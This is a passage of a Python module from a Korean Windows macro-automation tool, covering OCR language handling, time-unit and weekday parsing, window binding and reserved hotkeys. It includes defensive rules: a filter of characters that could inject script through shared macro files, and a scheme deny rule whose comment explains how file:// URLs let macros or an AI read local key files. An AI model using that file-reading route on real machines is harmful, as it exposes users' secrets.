# SPDX-FileCopyrightText: 2026 ORNel
# SPDX-License-Identifier: GPL-3.0-only
import threading
import time
import unicodedata
import random
import math
import os
import re
import keyboard
import base64
import ctypes
from ctypes import wintypes
import io
import cv2
import numpy as np
from PIL import Image
from datetime import datetime, timedelta
from contextlib import contextmanager, nullcontext

import window_utils  # 창 바인딩(사이클을 특정 창에 고정 + 상대 좌표) - _bind_cycle_window 참고
from variable_expressions import VariableExpressionError, evaluate_variable_expression
import workflow_inputs  # 실행 입력 계약(4.0b) - 선언 규칙·실행 전 검사·값 표기의 단일 공급원
import judgment  # AI 판단 계약(4.0c) - 판단 실행기·출력 형식·답 검사·결과의 단일 공급원
import command_shells
from backend import recording_media
from shown_text import shown_text  # 화면·로그에 보일 글: 자르지 않고, 아주 길 때만 남은 글자 수를 적는다
import irreversible  # 되돌릴 수 없는 액션 알아보기 - AI가 길을 정한 뒤 그 앞에서 멈춘다(_guard_irreversible)

import asyncio

# ── 글자 인식(OCR)이 한글을 읽을 수 있는가 ──────────────────────────────────
#
# Windows OCR은 **PC에 깔린 언어로만** 읽는다. 한국어가 없는 PC(영어 Windows 등)에서는
# 한글을 조용히 못 읽는다 - 오류가 나는 게 아니라 빈 결과나 엉뚱한 글자가 나온다.
# 그러면 사용자는 "화면에 분명히 떠 있는데 조건이 안 걸린다"만 보고, 좌표를 다시 찍거나
# 검색 범위를 바꾸는 헛수고를 한다. 원인은 PC 설정이라 Ornel 안에서는 고칠 수 없으므로,
# **한글을 찾거나 읽으려는 순간 이유와 고치는 법을 말해준다.**
#
# 판단은 이 한 곳에서만 한다. 실행 중 안내·만들 때 경고(/api/ocr/languages)·진단이
# 모두 ocr_language_status()를 부른다.
_HANGUL_RE = re.compile(r"[\u3131-\u318e\uac00-\ud7a3]")
# 언어팩 설치는 드문 일이고, 조건 폴링은 1초에도 여러 번 부른다. 30초면 설치 후 다시
# 켜지 않아도 곧 반영되면서 폴링마다 Windows에 묻지 않는다.
_OCR_STATUS_TTL = 30.0
_ocr_status_cache = None   # (monotonic 시각, 상태 dict)


def _create_ocr_engine():
    """글자를 읽는 두 함수와 언어 상태 확인이 **같은 방법으로** 엔진을 고른다.
    따로 고르면 "한국어로 읽을 수 있다"고 해놓고 실제로는 다른 언어로 읽는 일이 생긴다.

    Windows 언어 목록에서 **OCR을 지원하는 첫 번째 언어**가 뽑힌다. 그래서 한국어가
    깔려 있어도 영어가 목록 위에 있으면 영어로 읽는다."""
    import winrt.windows.media.ocr as ocr
    return ocr.OcrEngine.try_create_from_user_profile_languages()


def _ocr_available_tags():
    import winrt.windows.media.ocr as ocr
    return [str(lang.language_tag) for lang in ocr.OcrEngine.available_recognizer_languages]


_CJK_GAP = re.compile(r"(?<=[\u3040-\u30ff\u3400-\u9fff\uf900-\ufaff\uff66-\uff9f\u3000-\u303f\uff01-\uff60])"
                      r" +(?=[\u3040-\u30ff\u3400-\u9fff\uf900-\ufaff\uff66-\uff9f\u3000-\u303f\uff01-\uff60])")


def tidy_cjk_spaces(text, tag):
    """일본어·중국어 OCR은 글자(단어)마다 띄어 쓴 글을 돌려준다('東 京 都') - 그 사이 빈칸만 지운다(4차 점검 다른 나라 Windows).
    한국어는 띄어쓰기가 뜻이 있어 손대지 않는다. 그 밖의 글자(영문·숫자) 사이 빈칸도 그대로다."""
    lang = str(tag or "").lower().split("-")[0]
    if lang not in ("ja", "zh") or not text:
        return text
    return _CJK_GAP.sub("", text)


def _is_korean_tag(tag):
    return bool(tag) and str(tag).lower().split("-")[0] == "ko"


_KOREAN_OCR_SETTINGS_PATH = "Windows 설정 → 시간 및 언어 → 언어 및 지역"


def _korean_ocr_message(status):
    if status.get("korean_ready"):
        return None
    if status.get("error"):
        return ("Windows 텍스트 인식 기능을 사용할 수 없어 화면의 텍스트를 읽지 못합니다 "
                f"({status['error']})")
    if any(_is_korean_tag(t) for t in status.get("available") or []):
        engine = status.get("engine") or "다른 언어"
        return ("한국어 텍스트 인식은 설치돼 있지만 Windows 언어 목록에서 "
                f"{engine}이(가) 먼저라 화면의 한글을 읽지 못합니다 — "
                f"{_KOREAN_OCR_SETTINGS_PATH}에서 '한국어'를 맨 위로 올린 뒤 RUNNIVE를 다시 켜세요.")
    return ("이 PC에는 한국어 언어팩이 없어 화면의 한글을 읽지 못합니다 — "
            f"{_KOREAN_OCR_SETTINGS_PATH} → '언어 추가'에서 '한국어'를 설치한 뒤 "
            "RUNNIVE를 다시 켜세요. 영어·숫자는 지금도 읽을 수 있습니다.")


def ocr_language_status(force=False):
    """이 PC의 글자 인식 언어 상태.

    반환: {"engine": 실제로 읽을 언어 또는 None, "available": 깔린 언어들,
           "korean_ready": 한글을 읽을 수 있나, "message": 못 읽으면 이유와 고치는 법}"""
    global _ocr_status_cache
    now = time.monotonic()
    cached = _ocr_status_cache
    if not force and cached and now - cached[0] < _OCR_STATUS_TTL:
        return dict(cached[1])
    status = {"engine": None, "available": [], "korean_ready": False}
    try:
        status["available"] = _ocr_available_tags()
        engine = _create_ocr_engine()
        status["engine"] = str(engine.recognizer_language.language_tag) if engine else None
    except Exception as exc:
        status["error"] = f"{type(exc).__name__}: {exc}"
    status["korean_ready"] = _is_korean_tag(status["engine"])
    status["message"] = _korean_ocr_message(status)
    _ocr_status_cache = (now, status)
    return dict(status)


def korean_ocr_problem(texts):
    """한글을 찾거나 읽으려는데 이 PC가 한글을 못 읽으면 그 이유를, 아니면 None.

    texts=None은 "무엇을 읽을지 모른다"(화면 글자를 그대로 읽어 담기)는 뜻이다. 한글이
    있을 수 있으니 못 읽는 PC면 알린다. 찾을 글자가 정해져 있으면 **그 안에 한글이 있을
    때만** 알린다 - 영어 버튼만 찾는 매크로에까지 경고를 띄우면 경고를 무시하는 버릇이 든다."""
    if texts is not None and not any(_HANGUL_RE.search(str(t or "")) for t in texts):
        return None
    return ocr_language_status()["message"]


async def _winrt_ocr_async(pil_image):
    try:
        import winrt.windows.media.ocr as ocr
        import winrt.windows.graphics.imaging as imaging
        import winrt.windows.storage.streams as streams
        
        engine = _create_ocr_engine()
        if not engine:
            return ""
            
        img_bytes = io.BytesIO()
        pil_image.save(img_bytes, format='PNG')
        data = img_bytes.getvalue()
        
        stream = streams.InMemoryRandomAccessStream()
        data_writer = streams.DataWriter(stream)
        data_writer.write_bytes(data)
        await data_writer.store_async()
        
        decoder = await imaging.BitmapDecoder.create_async(stream)
        software_bitmap = await decoder.get_software_bitmap_async()
        
        result = await engine.recognize_async(software_bitmap)
        try:
            tag = str(engine.recognizer_language.language_tag)
        except Exception:
            tag = ""
        return tidy_cjk_spaces(result.text, tag)
    except ImportError:
        print("WinRT OCR is not installed. Please install winrt-Windows.Media.Ocr")
        return ""
    except Exception as e:
        global LAST_OCR_ERROR
        print("OCR Error:", e)
        LAST_OCR_ERROR = f"{type(e).__name__}: {e}"
        return ""

# 마지막 OCR 실패 이유(성공하면 비운다). OCR은 실패해도 빈 텍스트를 돌려줘 왔다 - 부르는 쪽이 '글자가 없음'과
# '읽지 못함'을 가를 수 있게 남긴다.
LAST_OCR_ERROR = None
OCR_MAX_SIDE = 9900          # WinRT OCR이 받는 그림 한 변의 한계(약 10000px) 바로 안쪽
OCR_SMALL_HEIGHT = 64
OCR_SMALL_WIDTH = 160
OCR_PAD = 10


def _ocr_prepare(pil_image):
    """→ (읽을 그림, 배율, 여백). **작은 글씨·좁은 영역은 키우고 둘레에 여백을 둔다**(1배로 읽으면 버튼에 딱 맞춘
    '확인' 영역은 빈 결과, 11px 글씨는 '획인'·'서장'으로 읽혔다 - 2026-10-17 실측). 한계를 넘는 큰 그림(모니터 여러 대)은
    줄인다 - 넘으면 OCR이 통째로 실패했다. 위치(상자)는 배율과 여백으로 되돌린다."""
    try:
        from PIL import Image, ImageOps
        w, h = pil_image.size
        scale = 1.0
        if h < OCR_SMALL_HEIGHT or w < OCR_SMALL_WIDTH:
            scale = 4.0 if h < 32 else 2.0      # 2026-10-17 실측: 11~13px 글씨 18개 중 1배 0개, 4배+여백30 17개
        if max(w, h) * scale > OCR_MAX_SIDE:
            scale = OCR_MAX_SIDE / float(max(w, h))
        image = pil_image.convert("RGB") if pil_image.mode not in ("RGB", "L") else pil_image
        if scale != 1.0:
            image = image.resize((max(1, int(round(w * scale))), max(1, int(round(h * scale)))), Image.LANCZOS)
        pad = 0
        if scale > 1.0:
            pad = OCR_PAD * 3 if scale >= 4.0 else OCR_PAD
            image = ImageOps.expand(image, border=pad, fill=image.getpixel((0, 0)))
        return image, scale, pad
    except Exception:
        return pil_image, 1.0, 0


def perform_ocr(pil_image):
    global LAST_OCR_ERROR
    image, _scale, _pad = _ocr_prepare(pil_image)
    try:
        text = asyncio.run(_winrt_ocr_async(image))
        LAST_OCR_ERROR = None
        return text
    except Exception as e:
        print("OCR Async Error:", e)
        LAST_OCR_ERROR = f"{type(e).__name__}: {e}"
        return ""


async def _winrt_ocr_boxes_async(pil_image):
    """perform_ocr와 같은 WinRT 엔진을 쓰되, 텍스트만이 아니라 단어별 위치까지 돌려준다.
    반환: [(word_text, x, y, w, h), ...] - 좌표는 넘긴 이미지의 픽셀 기준. "화면 인식 클릭"이
    텍스트의 화면 위치를 알아야 하기 때문에 필요하다(조건 평가는 위치가 필요없어 perform_ocr로
    충분하다). bounding_rect는 WinRT가 이미 단어마다 제공한다."""
    try:
        import winrt.windows.media.ocr as ocr
        import winrt.windows.graphics.imaging as imaging
        import winrt.windows.storage.streams as streams

        engine = _create_ocr_engine()
        if not engine:
            return []

        img_bytes = io.BytesIO()
        pil_image.save(img_bytes, format='PNG')
        data = img_bytes.getvalue()

        stream = streams.InMemoryRandomAccessStream()
        data_writer = streams.DataWriter(stream)
        data_writer.write_bytes(data)
        await data_writer.store_async()

        decoder = await imaging.BitmapDecoder.create_async(stream)
        software_bitmap = await decoder.get_software_bitmap_async()

        result = await engine.recognize_async(software_bitmap)
        words = []
        for line in result.lines:
            for word in line.words:
                r = word.bounding_rect
                words.append((word.text, float(r.x), float(r.y), float(r.width), float(r.height)))
        return words
    except ImportError:
        print("WinRT OCR is not installed. Please install winrt-Windows.Media.Ocr")
        return []
    except Exception as e:
        print("OCR Boxes Error:", e)
        return []


def perform_ocr_boxes(pil_image):
    global LAST_OCR_ERROR
    image, scale, pad = _ocr_prepare(pil_image)
    try:
        words = asyncio.run(_winrt_ocr_boxes_async(image))
        LAST_OCR_ERROR = None
    except Exception as e:
        print("OCR Boxes Async Error:", e)
        LAST_OCR_ERROR = f"{type(e).__name__}: {e}"
        return []
    if scale == 1.0 and not pad:
        return words
    return [(text, (x - pad) / scale, (y - pad) / scale, w / scale, h / scale) for text, x, y, w, h in words]


def expression_wait_seconds(expression, variables, run_count, unit="s"):
    """fx 수식 대기 한 번의 값(초). 계산할 수 없으면 VariableExpressionError.

    엔진(_calculate_action_wait_time)과 설정 창의 미리보기(/api/wait/expression/preview)가
    **같은 이 함수**를 쓴다 - 미리보기가 따로 계산하면 "미리보기는 2초라더니 실제로는
    고정 대기로 물러났다"가 생긴다. `반복횟수`는 이 스텝의 몇 번째 실행인지로 **0부터**
    센다(첫 실행 = 0). `현재값`도 같은 수를 가리킨다."""
    expression = str(expression or "").strip()
    if not expression:
        raise VariableExpressionError("대기 시간 수식이 비어 있습니다.")
    names = dict(variables or {})
    names["반복횟수"] = float(run_count)
    seconds = evaluate_variable_expression(expression, names, current_value=float(run_count))
    if not math.isfinite(seconds) or seconds < 0:
        raise VariableExpressionError(
            f"대기 시간은 0 이상의 유한한 숫자여야 합니다: {seconds}")
    return seconds * unit_to_seconds_multiplier(unit)


def unit_to_seconds_multiplier(unit):
    """Converts a time-unit code ("ms"/"s"/"m"/"h", legacy Korean labels also accepted) to a seconds multiplier.

    Unknown units fall through to seconds. That default is only safe because every unit anyone
    might reasonably write is listed - an unlisted spelling is silently 60x or 3600x wrong and
    shows up as a macro that finishes far too fast, which reads like a broken macro rather than a
    unit bug. "min"/"hr" are here for that reason: the UI writes "m"/"h", but scripts and agent
    payloads are typed by hand and those are the obvious spellings to reach for.
    같은 이유로 **앞뒤 공백·대소문자·긴 철자까지 받는다.** 위 설명이 "손으로 타이핑하는
    곳에서는 떠오르는 철자를 쓴다"고 해놓고 정작 `minutes`·`hours`·`M`·`"m "`를 빼두어서,
    그런 파일이 아무 말 없이 읽힌 뒤 5분을 5초로 기다렸다(실측). 알 수 없는 철자가 남으면
    script_format.check_state가 경고로 알려 준다 - 여기서 막지 않는 이유는 옛 저장 파일을
    못 열게 만들지 않기 위해서다.
    """
    key = str(unit or "").strip().casefold()
    if key in ("ms", "밀리초", "millisecond", "milliseconds", "msec", "msecs"):
        return 0.001
    if key in ("m", "min", "mins", "minute", "minutes", "분"):
        return 60.0
    if key in ("h", "hr", "hrs", "hour", "hours", "시간"):
        return 3600.0
    return 1.0  # "s" / "sec" / "seconds" / "초" / unspecified


# 위 함수가 **알아듣는** 시간 단위. script_format.check_state가 "이 철자는 초로 읽힙니다"를
# 경고할 때 쓴다. 목록을 늘릴 때는 반드시 위 함수와 같이 늘릴 것 - 한쪽만 고치면 경고가
# 거짓말을 한다(같은 계산을 두 곳에 두지 않기 위해 목록만 여기 둔다).
def _int_or_zero(value):
    """정수로 읽히면 그 값, 아니면 0(파일에 적힌 번호가 깨져 있어도 읽기를 막지 않는다)."""
    try:
        return int(value)
    except (TypeError, ValueError):
        return 0


# 키·붙여넣기를 받는 창이 이것이면 이번 실행에서 한 번 알린다(4차 점검 C2·C3).
BROWSER_PROCESSES = frozenset({"msedge.exe", "chrome.exe", "whale.exe", "firefox.exe"})
# 원격·가상 PC 클라이언트 - 그 PC가 클립보드 넘기기를 막아 두면 붙여넣기에 원격 쪽 옛 내용이 들어간다.
REMOTE_CLIENT_PROCESSES = frozenset({"mstsc.exe", "msrdc.exe", "cdviewer.exe", "wfica32.exe",
                                     "vmware-view.exe", "vmware-remotemks.exe", "vmconnect.exe"})
# 바탕화면·작업 표시줄(탐색기). 여기를 누른 것은 '다음 입력을 받을 창'을 정한 것이 아니다 - 바로가기로 다른 프로그램을 켠다.
SHELL_PROCESSES = frozenset({"explorer.exe"})

# 액션 이름표(id)에 쓸 수 없는 글자. 이름표는 화면 코드(onclick·data-*)에 그대로 들어가는 자리가 있어, 남이 만든
# 매크로 파일의 이름표에 `"` `'` `<`가 들어 있으면 파일을 여는 것만으로 RUNNIVE 화면에서 그 사람의 코드가 돌 수 있었다
# (2026-12-01 보안 검토). 화면 쪽도 고쳤지만(jsq·esc) 불러올 때 한 번 더 막는다. 만드는 이름표는 모두 영문·숫자·_다.
# 변수 이름은 따옴표·\·탭도 정식으로 지원하므로(tests/test_script_v2_writer.py) 막지 않는다 - 화면은 esc·jsq로만 넣는다.
UNSAFE_NAME_CHARS_RE = re.compile(r"[<>\"'`\\&\x00-\x1f]")

def web_url_refusal(url):
    """🌐 매크로의 웹 '주소 이동'이 갈 수 없는 주소면 그 까닭, 되면 None(2026-12-01 보안 검토).

    file:// 로 이 PC의 파일(열쇠 파일·문서)을 열고 '읽기'로 꺼내면, 프로그램 실행·명령이 막힌 실행이나 파일 권한이
    없는 AI도 PC의 파일을 읽을 수 있었다. 매크로는 웹(http·https)과 빈 페이지(about:blank)만 간다. 사람이 🌐 패널의
    '파일 열기'로 고른 HTML은 이 검사를 거치지 않는다(그 길은 매크로가 아니다). 'naver.com'처럼 앞부분이 없으면 https로 본다."""
    import urllib.parse
    text = str(url or "").strip()
    if not text or text.lower() == "about:blank":
        return None
    if "://" not in text and ":" in text.split("/", 1)[0] and not re.match(r"^[^:/]+:\d+(/|$)", text):
        scheme = text.split(":", 1)[0].lower()          # data:, javascript:, file: 처럼 // 없는 것
    else:
        scheme = urllib.parse.urlsplit(text if "://" in text else "https://" + text).scheme.lower()
    if scheme in ("http", "https"):
        return None
    return (f"매크로의 웹 주소 이동은 http·https 주소만 갑니다({scheme}: 는 갈 수 없습니다). "
            "이 PC의 파일을 열려면 🌐 브라우저 패널의 '파일 열기'를 사용하세요.")


# 비밀값을 붙여넣은 뒤 클립보드를 비우기까지 기다리는 시간(초). 대상 프로그램이 Ctrl+V로 읽을 틈은 둔다.
SECRET_CLIPBOARD_CLEAR_SECONDS = 2.0
# 클립보드 기록(Win+V)·클라우드 클립보드·감시 프로그램이 이 내용을 건너뛰라는 Windows 약속 형식들.
SECRET_CLIPBOARD_FORMATS = ("ExcludeClipboardContentFromMonitorProcessing",
                            "CanIncludeInClipboardHistory", "CanUploadToCloudClipboard")
# 매크로가 붙여넣는 보통 글은 Win+V 기록·클라우드 클립보드에만 빠지게 한다(4차 점검 B5) - 고객 정보가 기록에 쌓였다.
# '감시 프로그램도 건너뛰라'(Exclude…)는 비밀값에만 단다: 원격 데스크톱·가상 PC의 클립보드 넘기기가 그것을 보고
# 넘기지 않을 수 있어, 보통 붙여넣기가 원격 창에서 안 될 수 있다.
HISTORY_CLIPBOARD_FORMATS = ("CanIncludeInClipboardHistory", "CanUploadToCloudClipboard")

# ⏰ 시간 조건이 정한 시각 직후 1초 창을 놓쳤을 때 늦게라도 한 번 걸리는 한도(초). 그 시각 **전부터** 돌던
# 실행에만 쓴다 - 9시 1분에 시작한 매크로가 9시 예약을 곧바로 실행하면 그것대로 놀랍다.
TIME_CATCHUP_SECONDS = 180.0

# ⏰ '매일' 시간 조건의 요일(칸 weekdays: 0=월 ~ 6=일, datetime.weekday()와 같다). 비었거나 없으면 **매일**이다 -
# 옛 파일·옛 앱이 만든 조건은 그대로 매일 돈다. '평일 아침 9시'를 만들 길이 없었다(r9 테스터).
WEEKDAY_NAMES = ("월", "화", "수", "목", "금", "토", "일")
WEEKDAY_CODES = ("mon", "tue", "wed", "thu", "fri", "sat", "sun")   # .ams의 days= 표기
_WEEKDAY_WORDS = {
    "평일": (0, 1, 2, 3, 4), "weekdays": (0, 1, 2, 3, 4), "주말": (5, 6), "weekend": (5, 6),
    "매일": (), "daily": (), "everyday": (),
}


def time_condition_weekdays(cond):
    """'매일' 시간 조건이 걸리는 요일(정렬된 tuple). 매일이면(안 골랐거나 일곱 개 다) None.
    0~6이 아닌 값은 버린다 - 서버와 .ams 해석기가 먼저 막으므로 손으로 고친 파일에서만 생긴다."""
    raw = (cond or {}).get("weekdays")
    if not isinstance(raw, (list, tuple)) or not raw:
        return None
    days = set()
    for value in raw:
        if isinstance(value, bool):
            continue
        try:
            day = int(value)
        except (TypeError, ValueError):
            continue
        if 0 <= day <= 6:
            days.add(day)
    if not days or len(days) == 7:
        return None
    return tuple(sorted(days))


def weekday_label(days):
    """요일 묶음을 사람이 읽는 말로: 없음·일곱 개 → '매일', 월~금 → '평일', 토·일 → '주말', 그 밖 → '월·수·금'."""
    days = tuple(sorted(set(days or ())))
    if not days or len(days) == 7:
        return "매일"
    if days == (0, 1, 2, 3, 4):
        return "평일"
    if days == (5, 6):
        return "주말"
    return "·".join(WEEKDAY_NAMES[d] for d in days if 0 <= d <= 6)


def parse_weekdays(value):
    """요일 적기를 0~6 목록으로(정렬, 매일이면 빈 목록). [0, 4], '월,화', 'mon,tue', '평일'/'weekdays', '주말'/'weekend',
    '매일'/'daily'를 받는다. 모르는 값은 ValueError - 조용히 매일로 두면 '평일'이 주말에도 돈다."""
    if value is None:
        return []
    if isinstance(value, str):
        items = [part.strip() for part in value.replace("·", ",").split(",") if part.strip()]
    elif isinstance(value, (list, tuple)):
        items = list(value)
    else:
        raise ValueError(f"요일을 읽을 수 없습니다: {value!r}")
    days = set()
    for item in items:
        if isinstance(item, bool):
            raise ValueError(f"요일을 읽을 수 없습니다: {item!r}")
        if isinstance(item, int):
            day = item
        else:
            word = str(item).strip().casefold()
            if word in _WEEKDAY_WORDS:
                days.update(_WEEKDAY_WORDS[word])
                continue
            if word in WEEKDAY_CODES:
                day = WEEKDAY_CODES.index(word)
            elif word in WEEKDAY_NAMES:
                day = WEEKDAY_NAMES.index(word)
            elif word.isdigit():
                day = int(word)
            else:
                raise ValueError(f"'{item}'은(는) 요일이 아닙니다 (월~일, mon~sun, 0=월~6=일, 평일, 주말)")
        if not 0 <= day <= 6:
            raise ValueError(f"요일 번호 {day}은(는) 0(월)~6(일) 밖입니다")
        days.add(day)
    return [] if len(days) == 7 else sorted(days)


def daily_time_target(now, hour, minute, second, days=None):
    """'매일' 시간 조건이 지금 바라보는 회차. 오늘이 고른 요일이면 오늘 그 시각(이미 지났어도 - 감지 창·늦게 잡기·
    놓침 안내가 오늘 회차를 본다, 예전 '매일'과 같다). 아니면 다음 고른 요일의 그 시각이라 그때까지 기다린다."""
    today = now.replace(hour=hour, minute=minute, second=second, microsecond=0)
    if not days or now.weekday() in days:
        return today
    for ahead in range(1, 8):
        candidate = today + timedelta(days=ahead)
        if candidate.weekday() in days:
            return candidate
    return today


def previous_daily_run(now, hour, minute, second, days=None):
    """지금까지 온 회차 중 가장 최근 것. 00:00:20의 '매일 23:59:50'이면 어제 23:59:50 - 자정을 넘긴 회차를 잃지 않게."""
    today = now.replace(hour=hour, minute=minute, second=second, microsecond=0)
    for back in range(0, 8):
        candidate = today - timedelta(days=back)
        if candidate <= now and (not days or candidate.weekday() in days):
            return candidate
    return today - timedelta(days=1)


def next_daily_run(now, hour, minute, second, days=None):
    """다음에 실제로 걸릴 회차(지금보다 뒤). 금요일 10시의 '평일 09:00'이면 월요일 09:00 - 안내 글용."""
    today = now.replace(hour=hour, minute=minute, second=second, microsecond=0)
    for ahead in range(0, 8):
        candidate = today + timedelta(days=ahead)
        if candidate > now and (not days or candidate.weekday() in days):
            return candidate
    return today + timedelta(days=1)

# 묶은 창이 아직 없을 때 사이클 시작에서 기다리는 최대 시간(초). 0이면 기다리지 않는다.
BIND_WINDOW_WAIT_SECONDS = 10.0
BIND_WINDOW_POLL_SECONDS = 0.25


def windows_matching_binding(wb):
    """이 창 바인딩에 맞는 창들. 제목이 비어 있으면 빈 목록(= 아무 창이나 잡지 않는다).

    맞는 창이 여럿일 때 **말없이 하나를 고르면 안 되는 자리**가 네 곳이다 - 실행 중
    사이클 바인딩, F8 좌표 잡기, 기존 액션 일괄 변환, 녹화 시작 시 기준 잡기. 넷이
    각자 창을 찾으면 언젠가 하나만 고쳐지고 나머지는 남는다(실제로 그렇게 됐다).
    """
    import window_utils as _wu
    title = ((wb or {}).get("title_pattern") or "").strip()
    if not title:
        return []
    return _wu.find_windows(title, (wb or {}).get("process_name") or None)


def after_loop_wait_seconds(item):
    """실행 순서 줄의 '되풀이가 다 끝난 뒤 한 번 기다리기'(after_loop_wait, 초). 잘못됐거나 없으면 0.
    실행 후 대기(interval)는 **바퀴마다** 기다려, 반복이 끝난 뒤 한 번만 쉬는 길이 없었다(2026-11-22 10차 b)."""
    try:
        value = float((item or {}).get("after_loop_wait") or 0)
    except (TypeError, ValueError, OverflowError):
        return 0.0
    return value if math.isfinite(value) and value > 0 else 0.0


def search_window_of(cond):
    """🪟 그림·글자 조건의 '이 창 안에서만 찾기'(2026-11-22 r9a) - 창 바인딩과 같은 모양
    {"title_pattern", "process_name"}. 제목이 비었거나 화면을 보지 않는 조건이면 None(= 화면 전체)."""
    cond = cond or {}
    wb = cond.get("search_window")
    if cond.get("cond_type", "image") not in ("image", "text") or not isinstance(wb, dict):
        return None
    return wb if str(wb.get("title_pattern") or "").strip() else None


def condition_needs_full_ocr(cond):
    """이 조건을 보려면 화면 전체를 글자로 읽어야 하는가 - 글자 조건에 검색 영역도 찾을 창도 없을 때만.
    화면을 찍는 자리마다 이 판단을 따로 적었더니 '찾을 창'을 넣으면 여섯 곳을 다 고쳐야 했다 - 한 곳에 둔다
    (tests/test_search_in_window.py가 옛 식이 다시 생기면 알려 준다)."""
    cond = cond or {}
    return (cond.get("cond_type") == "text" and not cond.get("search_regions")
            and search_window_of(cond) is None)


def ambiguous_window_note(wb, matches, 무엇):
    """맞는 창이 여럿일 때 사용자에게 할 말. 하나뿐이면 None.

    `무엇`은 "잡을지"/"바꿀지"처럼 그 자리에서 하려던 일이다 - 같은 문장을 쓰되 무엇을
    못 정하는지는 자리마다 다르다."""
    if len(matches) <= 1:
        return None
    이름들 = ", ".join('"%s"' % (w.get("title") or "") for w in matches[:3])
    return (f"'{(wb or {}).get('title_pattern', '')}'에 맞는 창이 {len(matches)}개입니다"
            f"({이름들}). 어느 창을 기준으로 {무엇} 알 수 없으니, 창 제목을 더 자세히 "
            f"입력해 하나만 남겨 주세요.")


# 엔진이 **실행 중에 변수 목록에 넣어 주는** 이름.
# AI 실행에서 호출자가 넘길 입력도 아니다. 지금은 하나뿐이다:
#
#   반복횟수 : 대기 시간 수식에서 "지금이 몇 번째 실행인가"
#              (_calculate_action_wait_time이 계산 직전에 넣는다)
#
# 이것을 모르면 되는 기능이 거절당한다. `${반복횟수} * 0.5`로 대기를 늘리는 평범한
# 매크로가 AI 실행에서 "필요한 입력값이 없습니다: 반복횟수"로 막혔고, 스크립트 검사는
# "아무도 안 채우는 변수"라고 잘못 나무랐다. 더 나쁜 것은 그 오류가 시키는 대로 값을
# 넘기면 `${반복횟수}`가 **넘긴 숫자로 굳어져** 회차마다 늘어나는 대기가 사라진다는
# 점이다 - 오류를 따르면 조용히 틀리게 되는 길이다(변수에 값 저장에서 이미 한 번 겪은 일).
#
# **`현재값`/`current`는 여기 없다.** 그 둘은 변수 목록에 들어가는 것이 아니라 계산기가
# 따로 받는 값이라(evaluate_variable_expression의 current_value), 맨이름으로만 통하고
# `${현재값}`은 풀리지 않는다. 여기 넣으면 안 풀리는 참조를 "괜찮다"고 덮어 버린다.
ENGINE_PROVIDED_VARIABLES = frozenset(("반복횟수",))

KNOWN_TIME_UNITS = frozenset((
    "", "s", "sec", "secs", "second", "seconds", "초",
    "ms", "밀리초", "millisecond", "milliseconds", "msec", "msecs",
    "m", "min", "mins", "minute", "minutes", "분",
    "h", "hr", "hrs", "hour", "hours", "시간",
))


# 녹화에 **넣지 않는** 키 - 앱이 전역으로 가로채는 단축키다. 녹화해서 재생하면 매크로가 제 손으로
# 그 명령을 누르게 된다: Pause가 들어가면 재생 도중 스스로 일시정지하고, F10이 들어가면 스스로
# 정지한다. 예전 목록은 ["f10","f9","f11","f12","f8","escape"]였는데 실제로 거는 단축키와 어긋나 있었다.
#   - Pause·F7은 앱이 거는데 목록에 없어서 **녹화에 그대로 들어갔다**(실측)
#   - F11·F12는 아무도 안 거는데(예전 기능이 지워졌다) 목록에 남아, 대상 프로그램에서 누른
#     전체화면·개발자도구가 **조용히 녹화에서 빠졌다**
#   - "escape"는 실제 키 이름이 "esc"라서 애초에 걸린 적이 없었다
# ESC는 일부러 넣지 않는다: 좌표 캡처 중에만 뜻이 있고 녹화 중엔 앱이 아무것도 안 하므로, 그때 누른
# ESC는 사용자가 대상 프로그램에서 팝업을 닫는 등 **기록해야 하는** 동작이다.
# **backend/server.py의 keyboard.add_hotkey 목록과 같아야 한다**(ESC 제외) -
# tests/test_recording_reserved_keys.py가 두 곳을 맞대어 본다.
RECORDING_RESERVED_KEYS = frozenset({"f7", "f8", "f9", "f10", "pause"})
# 한/영을 바꾸는 키 이름들(한국어 자판에서는 오른쪽 Alt도 한/영이다). 녹화의 첫 키가 이것이면 그 순간
# 상태가 이미 바뀌었을 수 있어 한/영 상태를 적지 않는다.
HANGUL_TOGGLE_KEYS = frozenset({"hangul", "hanguel", "hangeul", "han/yeong", "한/영", "right alt", "kana"})

# ⌨️ 키보드 캡처(홈의 ⌨️ 키보드 버튼) 중에 **액션으로 넣지 않는** 키 = 앱 단축키 + ESC.
# 녹화와 달리 캡처 중의 ESC는 "캡처 끝내기"라는 뜻이 있다(on_esc_pressed). 예전 목록은
# ["f8","f9","f10","f11","f12","escape"]였고 녹화 목록과 똑같이 어긋나 있었다:
#   - 안내대로 **ESC로 끝내면 "esc" 키 액션이 하나 더 생겼다**("escape"는 실제 이름이 아니다, 실측)
#   - F7·Pause(앱 단축키)가 액션으로 들어갔다
#   - F11·F12는 아무도 안 거는데 캡처할 수 없었다
KEY_CAPTURE_RESERVED_KEYS = RECORDING_RESERVED_KEYS | {"esc"}

# 브라우저가 알려주는 키 이름(KeyboardEvent.key) → 키보드 라이브러리가 아는 이름.
# 액션 편집 창의 "키" 칸은 **화면(브라우저)에서** 누른 키를 받는다. 그 이름이 방향키는
# "ArrowUp", Windows 키는 "Meta", 스페이스는 " "인데, 매크로가 키를 누를 때 쓰는 keyboard
# 라이브러리는 이 이름들을 모른다("Key 'ArrowUp' is not mapped"). 그래서 편집 창에서 ↑를
# 넣은 액션은 저장은 되는데 **돌리면 키가 안 눌리고 "보내지 못했습니다"만 떴다**(실측).
# 표에 없는 이름은 그대로 둔다 - 이미 맞는 이름("up", "enter", "a")까지 바꾸면 안 된다.
_BROWSER_KEY_NAMES = {
    "arrowup": "up", "arrowdown": "down", "arrowleft": "left", "arrowright": "right",
    "up": "up", "down": "down", "left": "left", "right": "right",
    " ": "space", "spacebar": "space", "escape": "esc", "esc": "esc",
    "meta": "windows", "os": "windows", "win": "windows",
    "control": "ctrl", "altgraph": "alt gr", "contextmenu": "menu", "apps": "menu",
    "printscreen": "print screen", "pagedown": "page down", "pageup": "page up",
    "scrolllock": "scroll lock", "numlock": "num lock", "capslock": "caps lock",
    "hangulmode": "hangeul", "hanjamode": "hanja", "del": "delete",
    "audiovolumeup": "volume up", "audiovolumedown": "volume down", "audiovolumemute": "volume mute",
    "mediaplaypause": "play/pause media", "mediatracknext": "next track", "mediatrackprevious": "previous track",
    "mediastop": "stop media",
}


def _bare_key_name(name):
    """'left ctrl'·'Right Alt'·'control' 같은 이름을 견주기 쉬운 'ctrl'·'alt'로. 단축키 조합과 녹화된 키를 맞대어 볼 때만 쓴다."""
    key = str(name or "").strip().lower()
    for side in ("left ", "right "):
        if key.startswith(side):
